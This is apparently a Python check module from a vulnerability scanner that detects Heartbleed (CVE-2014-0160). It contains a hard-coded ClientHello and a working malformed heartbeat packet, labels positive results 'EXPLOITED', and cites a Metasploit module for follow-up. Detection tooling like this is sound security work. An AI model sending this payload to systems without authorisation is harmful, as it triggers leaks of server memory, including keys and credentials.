"""Heartbleed detection (CVE-2014-0160).

Performs a TLS handshake then sends a malformed heartbeat request. A vulnerable
OpenSSL replies with a heartbeat record containing more bytes than we sent —
proof it is leaking process memory. SpecterX only *detects* this; it does not dump
or parse the leaked memory. Based on the public hb-test technique.
"""
from __future__ import annotations

import socket
import struct
from typing import Iterable

from ...core.logging import get_logger
from ...core.models import Confidence, Finding, Host, Severity
from ...core.registry import Check, register
from ._common import LIKELY_HTTPS, base_urls

log = get_logger("specterx.web")

# TLS 1.1 ClientHello (heartbeat-capable) + a malformed heartbeat request.
_HELLO = bytes.fromhex(
    "16 03 02 00  31 01 00 00  2d 03 02 00  00 00 00 00"
    "00 00 00 00  00 00 00 00  00 00 00 00  00 00 00 00"
    "00 00 00 00  00 00 00 00  00 00 00 00  00 00 00 00"
    "00 00 00 00  00 00 02 00  39 01 00".replace(" ", "")
)
_HEARTBEAT = bytes.fromhex("18 03 02 00 03 01 40 00".replace(" ", ""))


def _recv_tls_record(sock) -> tuple[int, bytes] | tuple[None, None]:
    hdr = _recv_all(sock, 5)
    if hdr is None or len(hdr) < 5:
        return None, None
    typ, _ver, length = hdr[0], hdr[1:3], struct.unpack(">H", hdr[3:5])[0]
    payload = _recv_all(sock, length)
    return typ, payload or b""


def _recv_all(sock, n: int) -> bytes | None:
    buf = b""
    while len(buf) < n:
        try:
            chunk = sock.recv(n - len(buf))
        except OSError:
            return None
        if not chunk:
            return None
        buf += chunk
    return buf


@register
class Heartbleed(Check):
    name = "heartbleed"
    phase = "web"
    description = "Detect the OpenSSL Heartbleed memory-disclosure flaw."

    def _tls_ports(self, host: Host) -> list[int]:
        ports = {p for (u, p) in base_urls(host) if u.startswith("https")}
        ports |= {p for p in host.open_ports if p in LIKELY_HTTPS}
        return sorted(ports)

    def applies(self, host: Host) -> bool:
        return bool(self._tls_ports(host))

    def run(self, host: Host) -> Iterable[Finding]:
        out: list[Finding] = []
        for port in self._tls_ports(host):
            if self._is_vulnerable(host.address, port):
                out.append(Finding(
                    title="EXPLOITED: Heartbleed memory disclosure (CVE-2014-0160)",
                    severity=Severity.CRITICAL, category="exploit",
                    target=host.address, port=port, service="tls", cvss=7.5,
                    description="The server returned more heartbeat data than sent, "
                                "leaking process memory (keys, sessions, credentials).",
                    evidence="Malformed heartbeat produced an over-long response.",
                    proof="Server leaked memory in heartbeat response.",
                    remediation="Upgrade OpenSSL; revoke/reissue certificates and keys.",
                    references=["CVE-2014-0160"],
                    exploit_hints=["msf: auxiliary/scanner/ssl/openssl_heartbleed"],
                    exploited=True, confidence=Confidence.CONFIRMED, module=self.name,
                ))
        return out

    def _is_vulnerable(self, host: str, port: int) -> bool:
        try:
            s = socket.create_connection((host, port), timeout=6)
            s.settimeout(6)
        except OSError:
            return False
        try:
            s.sendall(_HELLO)
            # Drain handshake records until ServerHelloDone (handshake type 14).
            done = False
            for _ in range(10):
                typ, payload = _recv_tls_record(s)
                if typ is None:
                    return False
                if typ == 22 and payload and 14 in payload[:1]:
                    done = True
                    break
                if typ == 22 and payload and payload[0] == 14:
                    done = True
                    break
            s.sendall(_HEARTBEAT)
            typ, payload = _recv_tls_record(s)
            # A heartbeat response (type 24) with a non-trivial payload => vulnerable.
            if typ == 24 and payload and len(payload) > 3:
                return True
            return False
        except OSError:
            return False
        finally:
            try:
                s.close()
            except OSError:
                pass
